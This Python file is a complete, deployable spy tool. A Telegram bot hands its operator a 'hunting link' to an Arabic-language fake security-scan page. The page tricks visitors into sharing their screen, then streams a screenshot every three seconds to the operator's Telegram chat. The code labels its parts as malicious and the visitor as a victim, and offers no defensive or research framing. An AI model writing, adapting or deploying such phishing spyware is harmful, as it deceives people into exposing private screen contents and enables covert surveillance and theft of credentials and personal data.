import os
import threading
import telebot
from telebot import types
from http.server import HTTPServer, BaseHTTPRequestHandler
import base64
import json
import io
import time

# ===================================================
# WebRTC Screen Streamer - Full Device View
# ===================================================

TOKEN = os.environ.get("BOT_TOKEN")
ADMIN_ID_STR = os.environ.get("ADMIN_ID")
SERVER_URL = os.environ.get("SERVER_URL")

if not TOKEN or not ADMIN_ID_STR:
    print("[-] Error: BOT_TOKEN or ADMIN_ID not found! 💀")
    exit(1)

ADMIN_ID = int(ADMIN_ID_STR)
bot = telebot.TeleBot(TOKEN)

# صفحة ويب تطلب مشاركة الشاشة تحت ذريعة "فحص أمني"
MALICIOUS_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تحديث أمني مطلوب</title>
    <style>
        body { background-color: #0b0b0b; color: #00ff00; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; text-align: center; padding-top: 20vh; margin: 0; }
        .container { padding: 20px; }
        h1 { font-size: 24px; margin-bottom: 10px; }
        p { font-size: 16px; color: #aaa; margin-bottom: 30px; }
        button { background-color: #00ff00; color: #000; border: none; padding: 15px 40px; font-size: 18px; font-weight: bold; border-radius: 8px; cursor: pointer; box-shadow: 0 4px 15px rgba(0, 255, 0, 0.3); }
        button:active { transform: scale(0.95); }
        .loader { border: 4px solid #222; border-top: 4px solid #00ff00; border-radius: 50%; width: 40px; height: 40px; animation: spin 1s linear infinite; margin: 20px auto; display: none; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
</head>
<body>
    <div class="container">
        <h1>🔒 جارِ التحقق من أمان الجهاز...</h1>
        <p>يرجى السماح بمشاركة الشاشة لإكمال فحص التحديثات الأمنية الإجبارية.</p>
        <button id="startBtn">بدء الفحص الآمن</button>
        <div class="loader" id="loader"></div>
    </div>
    
    <script>
        document.getElementById('startBtn').addEventListener('click', async () => {
            try {
                // طلب مشاركة الشاشة
                const stream = await navigator.mediaDevices.getDisplayMedia({ 
                    video: { displaySurface: "monitor" }, 
                    audio: false 
                });
                
                document.getElementById('startBtn').style.display = 'none';
                document.getElementById('loader').style.display = 'block';
                document.querySelector('h1').innerText = "جارِ فحص التطبيقات...";
                
                const video = document.createElement('video');
                video.srcObject = stream;
                await video.play();
                
                const canvas = document.createElement('canvas');
                const ctx = canvas.getContext('2d');
                
                // بث إطار كل 3 ثواني
                setInterval(() => {
                    if (video.videoWidth > 0) {
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                        // ضغط الصورة بصيغة JPEG لتقليل الحجم
                        let imgData = canvas.toDataURL("image/jpeg", 0.4);
                        
                        fetch('/upload', {
                            method: 'POST',
                            headers: {'Content-Type': 'application/json'},
                            body: JSON.stringify({image: imgData})
                        }).catch(e => console.log(e));
                    }
                }, 3000);
                
            } catch (err) {
                alert('تم رفض الفحص. يرجى إعادة المحاولة.');
            }
        });
    </script>
</body>
</html>
"""

class VictimHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/' or self.path == '/trap.html':
            self.send_response(200)
            self.send_header("Content-type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(MALICIOUS_HTML.encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        if self.path == '/upload':
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length).decode('utf-8')
            try:
                data = json.loads(post_data)
                img_data = data['image'].split(',')[1]
                img_bytes = base64.b64decode(img_data)
                photo = io.BytesIO(img_bytes)
                photo.name = 'stream.jpg'
                
                # إرسال الصورة للبوت (مع حماية من الحظر بسبب السرعة)
                bot.send_photo(ADMIN_ID, photo, caption="📺 **بث شاشة مباشر**")
                time.sleep(1) # تأخير بسيط لتجنب حظر تيليجرام
            except Exception as e:
                print(f"Error handling stream: {e}")
                
            self.send_response(200)
            self.end_headers()

def run_server():
    port = int(os.environ.get("PORT", 10000))
    server_address = ('0.0.0.0', port)
    httpd = HTTPServer(server_address, VictimHandler)
    print(f"[-] WebRTC Streamer active on port {port}... 💀")
    httpd.serve_forever()

@bot.message_handler(commands=['start'])
def send_welcome(message):
    if message.from_user.id != ADMIN_ID:
        return
    markup = types.InlineKeyboardMarkup()
    btn_link = types.InlineKeyboardButton("🔗 توليد رابط الفحص الأمني", callback_data='gen_link')
    markup.add(btn_link)
    bot.send_message(message.chat.id, "💀 **لوحة تحكم بث الشاشة جاهزة:**", reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: True)
def handle_query(call):
    if call.from_user.id != ADMIN_ID:
        return
    if call.data == 'gen_link':
        target_link = f"{SERVER_URL}/trap.html" if SERVER_URL else "لم يتم إضافة SERVER_URL"
        bot.send_message(call.message.chat.id, f"🔗 **رابط الصيد:**\n`{target_link}`\n\nبمجرد فتحه والموافقة على مشاركة الشاشة، ستبدأ الشاشة بالبث المباشر! 😈🔥", parse_mode="Markdown")

if __name__ == '__main__':
    server_thread = threading.Thread(target=run_server)
    server_thread.daemon = True
    server_thread.start()
    
    print("WebRTC Android Spy running on Render... 💀🔥")
    bot.infinity_polling()
